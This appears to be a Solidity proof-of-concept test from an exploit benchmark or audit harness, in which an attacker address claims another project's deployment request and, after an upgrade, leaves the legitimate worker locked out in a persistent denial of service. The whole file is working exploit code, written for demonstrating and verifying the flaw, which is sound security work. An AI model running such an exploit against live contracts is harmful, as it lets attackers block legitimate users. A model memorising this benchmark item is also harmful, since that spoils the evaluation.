// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address internal user = address(0x1234);
    address internal legitWorker = address(0x5678);
    address internal attacker = address(0x9ABC);
    bytes32 internal projectA = keccak256("projectA");
    bytes32 internal projectB = keccak256("projectB");
    bytes32 internal requestA;
    bytes32 internal requestB;

    function _createDeployment(bytes32 pid, string memory proposal) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        requestA = _createDeployment(projectA, "proposalA");
        requestB = _createDeployment(projectB, "proposalB");

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectA, requestA)
        );
        assertTrue(okBefore, "legit claim before should succeed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, requestB);

        blueprint.upgradeProject(projectB);

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectB, requestB)
        );
        assertFalse(okAfter, "legit claim after should revert (DoS persists)");

        vm.prank(user);
        (bool success, ) = address(blueprint).call(
            abi.encodeWithSelector(
                BlueprintCore.createProjectIDAndDeploymentRequest.selector,
                projectB,
                "proposalB2",
                "https://example.com"
            )
        );
        assertFalse(success, "fresh deployment request on same project should revert");

        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status should remain Pickup");
        assertEq(worker, attacker, "worker should remain attacker");
    }
}
